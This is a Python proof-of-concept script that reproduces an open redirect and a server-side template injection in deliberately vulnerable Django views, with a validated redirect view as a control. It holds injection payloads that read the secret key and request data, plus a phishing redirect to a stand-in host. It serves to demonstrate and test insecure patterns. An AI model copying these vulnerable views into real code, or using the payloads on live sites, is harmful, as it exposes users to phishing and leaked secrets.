"""
PoC for the two Django findings: both are vulnerable *application patterns*
(things a developer can write that Django does not protect against by
itself), not bugs in Django's own code. Django 6.1.4 had zero known
advisories at the time of this test.

Self-contained: configures Django in-process (no manage.py / project files
needed) and drives it with Django's test client. No network traffic.

    python django_poc.py
"""
import django
from django.conf import settings

if not settings.configured:
    settings.configure(
        DEBUG=False,
        SECRET_KEY="DUMMY-SECRET-KEY-FOR-POC-ONLY",
        ALLOWED_HOSTS=["testserver"],
        ROOT_URLCONF=__name__,
        DATABASES={},
        TEMPLATES=[{"BACKEND": "django.template.backends.django.DjangoTemplates", "APP_DIRS": False}],
        MIDDLEWARE=[],
    )
django.setup()

from django.http import HttpResponse, HttpResponseRedirect
from django.template import engines
from django.test import Client
from django.urls import path

CHECKS = []


def check(fn):
    CHECKS.append(fn)
    return fn


# ------------------------------------------------------------- vulnerable views

def vulnerable_redirect(request):
    """Common real-world mistake: redirecting to a user-supplied URL with no
    validation. Django ships django.utils.http.url_has_allowed_host_and_scheme()
    for exactly this -- its own LoginView uses it -- but a view that skips it
    is an open redirect."""
    target = request.GET.get("next", "/")
    return HttpResponseRedirect(target)


def safe_redirect(request):
    """The correct pattern, for comparison."""
    from django.utils.http import url_has_allowed_host_and_scheme

    target = request.GET.get("next", "/")
    if url_has_allowed_host_and_scheme(target, allowed_hosts={request.get_host()}):
        return HttpResponseRedirect(target)
    return HttpResponseRedirect("/")


def vulnerable_template_from_string(request):
    """Common real-world mistake: building a template from untrusted input
    (e.g. an admin-configurable email subject/body) instead of passing that
    input as context. Whatever is in the render context becomes readable
    through Django template syntax."""
    name = request.GET.get("name", "world")
    django_engine = engines["django"]
    template = django_engine.from_string("Hello, " + name + "!")
    return HttpResponse(template.render({"request": request, "settings": settings}))


urlpatterns = [
    path("redirect", vulnerable_redirect),
    path("redirect-safe", safe_redirect),
    path("greet-unsafe", vulnerable_template_from_string),
]

client = Client()


# ---------------------------------------------------------------------- checks

@check
def open_redirect_unvalidated_next():
    r = client.get("/redirect", {"next": "http://evil.test/phish"})
    loc = r.headers.get("Location", "")
    leaked = "evil.test" in loc and r.status_code in (301, 302, 303, 307, 308)
    return leaked, f"GET /redirect?next=http://evil.test/phish -> {r.status_code} Location: {loc!r}"


@check
def safe_redirect_is_not_vulnerable():
    """Control: the validated view should refuse the same payload."""
    r = client.get("/redirect-safe", {"next": "http://evil.test/phish"})
    loc = r.headers.get("Location", "")
    still_vulnerable = "evil.test" in loc
    return still_vulnerable, f"(control, expect 'not reproduced') -> {r.status_code} Location: {loc!r}"


@check
def ssti_via_template_from_string():
    r = client.get("/greet-unsafe", {"name": "{{settings.SECRET_KEY}}"})
    body = r.content.decode(errors="replace")
    leaked = "DUMMY-SECRET-KEY-FOR-POC-ONLY" in body
    return leaked, f"GET /greet-unsafe?name={{{{settings.SECRET_KEY}}}} -> body: {body!r}"


@check
def ssti_reads_request_internals():
    r = client.get("/greet-unsafe", {"name": "{{request.META.REMOTE_ADDR}}"})
    body = r.content.decode(errors="replace")
    leaked = "127.0.0.1" in body
    return leaked, f"GET /greet-unsafe?name={{{{request.META.REMOTE_ADDR}}}} -> body: {body!r}"


def main():
    print(f"django {django.get_version()}\n")
    for fn in CHECKS:
        try:
            reproduced, detail = fn()
            status = "REPRODUCED" if reproduced else "not reproduced"
        except Exception as exc:
            status, detail = "ERROR", f"{type(exc).__name__}: {exc}"
        print(f"[{status:^14}] {fn.__name__}\n{'':17}{detail}")


if __name__ == "__main__":
    main()
